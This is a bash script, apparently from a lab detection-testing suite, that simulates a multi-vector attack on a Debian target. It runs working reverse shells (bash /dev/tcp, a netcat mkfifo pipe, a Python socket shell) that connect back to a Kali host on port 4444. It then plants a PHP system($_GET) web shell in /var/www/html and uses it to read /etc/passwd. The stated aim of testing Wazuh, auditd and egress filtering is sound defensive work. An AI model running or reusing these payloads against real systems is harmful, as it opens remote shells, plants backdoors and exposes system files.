#!/usr/bin/env bash
# Scenario 06: Multi-Vector Reverse Shells & Persistence (Ignite PDF Reference)
# Difficulty: MEDIUM
# MITRE ATT&CK: T1059.004 (Unix Shell), T1059.006 (Python), T1105 (Ingress Tool Transfer), T1505.003 (Web Shell)

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "${SCRIPT_DIR}/../lib_attack.sh" 2>/dev/null || source "${SCRIPT_DIR}/lib_attack.sh"

KALI_IP="192.168.122.2"

init_attack_log \
  "06_ignite_reverse_shells" \
  "Multi-Vector Reverse Shells (Bash, Python, FIFO, PHP)" \
  "MEDIUM" \
  "Simulates various reverse shell establishment techniques from the Ignite reference (Bash TCP /dev/tcp, mkfifo Netcat pipe, Python socket shell, and PHP RCE/webshell drop) to evaluate Wazuh FIM, auditd execve, and network egress detection." \
  "Enable auditd execve logging for /bin/sh and /bin/bash, monitor /var/www/html with Wazuh FIM (realtime), and configure nftables egress filtering to block unexpected outbound connections on ports 4444/443."

# Helper pour tester un reverse shell de façon vérifiable : on envoie "id; hostname" dans le listener nc
test_revshell_vector() {
  local label="$1"
  local remote_payload="$2"
  local tmp_out
  tmp_out=$(mktemp)

  # On ouvre le listener nc sur Kali avec un pipe qui envoie "id && hostname && exit" dès connexion
  ( printf "id && hostname && exit\n" | timeout 6 nc -lnvp 4444 > "$tmp_out" 2>/dev/null ) &
  local nc_pid=$!
  sleep 1

  # On exécute le reverse shell sur la cible Debian
  remote_devuser "$remote_payload" >/dev/null 2>&1 || true
  wait "$nc_pid" 2>/dev/null || true

  local res
  res=$(cat "$tmp_out")
  rm -f "$tmp_out"
  out_msg "$label" "$res"
}

# Step 1: Verification du listener Netcat
log_step 1 "T1059.004" "N/A (Attacker Listener)" \
  "Verify Netcat C2 listener availability on Kali (port 4444)" \
  "printf 'id && hostname && exit\n' | nc -lnvp 4444"
out_msg "Listener prêt" "nc -lnvp 4444 sera lancé dynamiquement à chaque vecteur pour capturer le shell"

# Step 2: Bash /dev/tcp Reverse Shell execution on Target
log_step 2 "T1059.004" "5402,auditd_execve" \
  "Execute Bash /dev/tcp interactive reverse shell connecting back to Kali:4444" \
  "bash -c 'bash -i >& /dev/tcp/${KALI_IP}/4444 0>&1'"
test_revshell_vector "Bash /dev/tcp Shell" "timeout 4 bash -c 'bash -i >& /dev/tcp/${KALI_IP}/4444 0>&1' || true"

# Step 3: Netcat mkfifo named pipe Reverse Shell
log_step 3 "T1059.004" "auditd_execve,syscheck" \
  "Execute Netcat mkfifo named pipe reverse shell (/tmp/f)" \
  "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc ${KALI_IP} 4444 >/tmp/f"
test_revshell_vector "Netcat mkfifo Shell" "rm -f /tmp/f; mkfifo /tmp/f; timeout 4 sh -c 'cat /tmp/f | /bin/sh -i 2>&1 | nc ${KALI_IP} 4444 >/tmp/f' || true; rm -f /tmp/f"

# Step 4: Python3 Socket Reverse Shell
log_step 4 "T1059.006" "auditd_execve" \
  "Execute Python3 inline socket reverse shell connecting back to Kali:4444" \
  "python3 -c 'import socket,subprocess,os;s=socket.socket(...);s.connect((\"${KALI_IP}\",4444));...'"
test_revshell_vector "Python3 Reverse Shell" "timeout 4 python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"${KALI_IP}\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])' || true"

# Step 5: Drop a Basic PHP RCE / Web Shell in /var/www/html (Ignite HackTool method)
log_step 5 "T1505.003" "554,550,31101" \
  "Drop a basic PHP RCE webshell (/var/www/html/ignite_shell.php) and trigger remote command execution" \
  "echo '<?php system(\$_GET[\"cmd\"]); ?>' > /var/www/html/ignite_shell.php && curl -s http://${TARGET_IP}/ignite_shell.php?cmd=id"
remote_gtfobins_root "echo '<?php system(\$_GET[\"cmd\"]); ?>' > /var/www/html/ignite_shell.php && chown www-data:www-data /var/www/html/ignite_shell.php" >/dev/null 2>&1 || true
sleep 1

RET_WEB1=$(curl -s "http://${TARGET_IP}/ignite_shell.php?cmd=id")
out_msg "WebShell RCE (?cmd=id)" "$RET_WEB1"

RET_WEB2=$(curl -s "http://${TARGET_IP}/ignite_shell.php?cmd=head+-n+3+/etc/passwd")
out_msg "WebShell RCE (?cmd=head /etc/passwd)" "$RET_WEB2"

finalize_attack_log
